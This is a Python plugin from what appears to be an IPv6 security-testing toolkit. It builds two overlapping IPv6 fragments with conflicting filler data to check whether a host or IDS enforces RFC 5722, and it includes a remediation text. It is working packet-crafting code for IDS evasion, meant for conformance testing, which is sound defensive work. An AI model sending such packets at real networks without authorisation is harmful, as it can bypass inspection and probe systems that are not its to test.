"""Overlapping fragments (survey 2.7).

Root cause: two fragments of one datagram can claim overlapping byte ranges with
different contents. Stacks historically disagreed on which copy wins (first, last,
favour-new), so an attacker who knows the target's reassembly policy can present one
payload to an inspecting IDS/firewall and have a different one reassembled by the host -
classic inspection evasion. RFC 5722 fixes this by requiring the *entire* datagram to be
dropped on any overlap; this module emits a clean overlap so you can confirm a target or
middlebox actually enforces that.
"""
from __future__ import annotations

import random

from scapy.layers.inet6 import IPv6, IPv6ExtHdrFragment
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class OverlapFragments(AttackPlugin):
    id = "frag-overlap"
    name = "Overlapping fragments"
    category = "frag"
    aliases = ("overlap",)
    description = (
        "Send two fragments of one datagram whose byte ranges overlap with conflicting "
        "data (RFC 5722) to test inconsistent reassembly / IDS evasion."
    )
    survey_ref = "2.7"
    rfc_refs = ("RFC 5722", "RFC 8200 Sec 4.5")
    efficacy = (
        "Only against a stack or IDS that does not drop overlapping fragments (RFC 5722 "
        "requires discard); compliant reassembly defeats it - an IDS-evasion/conformance test."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("id", "fragment identification (shared by both fragments)",
                         default=None, type=lambda s: int(str(s), 0)),
            PluginOption("nexthdr", "Next Header value carried by the fragments "
                         "(59 = no next header, 58 = ICMPv6)", default=59, type=int),
            PluginOption("dst-mac", "explicit dst MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        dst = ctx.target_host("2001:db8::1")
        fid = ctx.opt("id")
        fid = int(fid) if fid is not None else random.getrandbits(32)
        nh = int(ctx.opt("nexthdr", 59))

        dst_mac = wire.peer_mac(dst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(dst, src_mac, dst_mac)

        # frag A covers bytes 0..15; frag B starts at byte 8 (offset=1, in 8-octet units)
        # and covers 8..23 - so bytes 8..15 are claimed twice with different fill.
        frag_a = (eth / IPv6(src=src_ip, dst=dst)
                  / IPv6ExtHdrFragment(id=fid, offset=0, m=1, nh=nh) / Raw(b"\x11" * 16))
        frag_b = (wire.ether_for(dst, src_mac, dst_mac) / IPv6(src=src_ip, dst=dst)
                  / IPv6ExtHdrFragment(id=fid, offset=1, m=0, nh=nh) / Raw(b"\x22" * 16))
        return [frag_a, frag_b]

    def remediation(self) -> str:
        return (
            "Drop the entire datagram on any fragment overlap (RFC 5722); ensure the IDS "
            "and the end host share one reassembly policy. Prefer RFC 6980 (no fragmented ND)."
        )
